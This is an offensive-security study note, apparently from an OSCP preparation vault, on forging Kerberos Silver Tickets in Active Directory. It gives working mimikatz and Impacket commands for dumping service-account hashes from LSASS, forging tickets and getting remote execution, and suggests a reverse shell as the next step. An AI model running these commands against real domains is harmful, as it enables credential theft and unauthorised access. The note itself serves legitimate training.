# Silver Ticket

## When

You have the **NTLM hash of a service account** and want to access the service it runs, without touching the DC.

## Goal

Forge a service ticket (TGS) for a target SPN, signed with the service account's hash, and use it to reach that service as any user.

## How it works

A service ticket is encrypted with the **service account's** password hash. The service decrypts it locally and trusts the group memberships written inside it: it does not ask the DC to validate the PAC.

So with the service account hash you can build a ticket for any user, with any group membership, and the service accepts it.

> No DC contact, no `krbtgt`, no Domain Admin. Only the service account hash.

### What you need

```text
1. NTLM hash of the service account   # from LSASS, Kerberoast, or a config file
2. Domain SID                          # whoami /user, minus the RID
3. Target SPN                          # service/host:port
4. Domain name                         # corp.com
```

### Limits

```text
Network logon only (type 3)     # no RDP, no interactive logon
Works only for that service     # a CIFS ticket does not open WinRM
PAC validation must be off      # default for most services
```

> If the same SPN is registered on several servers, the same ticket works against all of them.

## Enumeration

### 1. Service account hash

```powershell
.\mimikatz.exe
privilege::debug
sekurlsa::logonpasswords
```

> Look for the account that owns the SPN. A Kerberoast hash is not enough: you need the NTLM hash, so crack it first or dump it from LSASS.

### 2. Domain SID

```cmd
whoami /user
```

```text
User name  SID
========== ==============================================
CORP\user  S-1-5-21-1987370270-658905905-1781884369-1105
```

> Remove the last part (the RID, `-1105`). What remains is the domain SID.

```powershell
Get-DomainSID
```

> PowerView equivalent.

### 3. Target SPN

```text
<service>/<host>:<port>

HTTP/web04.corp.com:80
CIFS/fileserver.corp.com:445
MSSQL/sql01.corp.com:1433
HOST/dc01.corp.com
```

> `HOST` is the SPN used by services like WMI, PsExec and scheduled tasks: a `HOST` silver ticket is often the most useful.

## Attacks

### 1. Mimikatz (from a Windows host)

```powershell
.\mimikatz.exe
kerberos::purge
kerberos::golden /sid:<domain-sid> /domain:<domain> /ptt /target:<target-host> /service:<service> /rc4:<service-ntlm> /user:<any-user>
```

> Despite the name, `kerberos::golden` with `/service` and `/rc4` builds a **silver** ticket. `/ptt` injects it into the current session.

```powershell
klist
```

> Confirms the ticket is in memory. Look for the service name in the output.

### 2. Impacket (from Kali)

```shell
impacket-ticketer -nthash <service-ntlm> -domain-sid <domain-sid> -domain <domain> -spn <service>/<host> <any-user>
```

> Writes `<user>.ccache` in the current directory.

```shell
export KRB5CCNAME=<user>.ccache
impacket-psexec -k -no-pass <domain>/<user>@<host>.<domain>
```

> `-k -no-pass` uses the ccache. The target must be a hostname that resolves: add it to `/etc/hosts`.

### 3. Use the ticket

```powershell
dir \\<host>\c$                    # CIFS ticket
.\PsExec.exe \\<host> cmd.exe      # HOST ticket
```

```shell
impacket-wmiexec -k -no-pass <domain>/<user>@<host>.<domain>
```

> Match the ticket to the service: a `CIFS` ticket opens SMB shares, a `HOST` ticket allows remote execution, an `HTTP` ticket reaches WinRM or IIS.

## Choosing the service

| SPN | Gives you |
| --- | --- |
| `CIFS` | SMB shares, `c$`, file read and write |
| `HOST` | WMI, PsExec, scheduled tasks: remote execution |
| `HTTP` | WinRM, IIS, web apps with Windows auth |
| `MSSQL` | database access as the service account |
| `LDAP` | directory queries as the service account |

> `HOST` is usually the best target: it covers the services used for remote execution.

## Dangerous Settings

```text
Service account with a weak password   # Kerberoast → NTLM → silver ticket
Service account is local admin         # HOST ticket gives execution
Same SPN on many servers               # one ticket, many hosts
PAC validation disabled                # the ticket is accepted
```

## Next

| Finding | Go to |
| --- | --- |
| Remote execution | reverse shell, then privesc |
| Need the service hash | [[OSCP/TTP/🗄️ Active Directory/Credential Access/Kerberoasting\|Kerberoasting]] then crack |
| Have `krbtgt` instead | [[OSCP/TTP/🗄️ Active Directory/Lateral Movement/Golden Ticket\|Golden Ticket]] |
| Ticket in memory | [[OSCP/TTP/🗄️ Active Directory/Lateral Movement/Pass The Ticket\|Pass The Ticket]] |

## Related

- [[OSCP/TTP/🗄️ Active Directory/Lateral Movement/Golden Ticket|Golden Ticket]]
- [[OSCP/TTP/🗄️ Active Directory/Lateral Movement/Pass The Ticket|Pass The Ticket]]
- [[OSCP/TTP/🗄️ Active Directory/Credential Access/Kerberoasting|Kerberoasting]]
- [[OSCP/TTP/🗄️ Active Directory/Credential Access/Notes Theory|Notes Theory]]
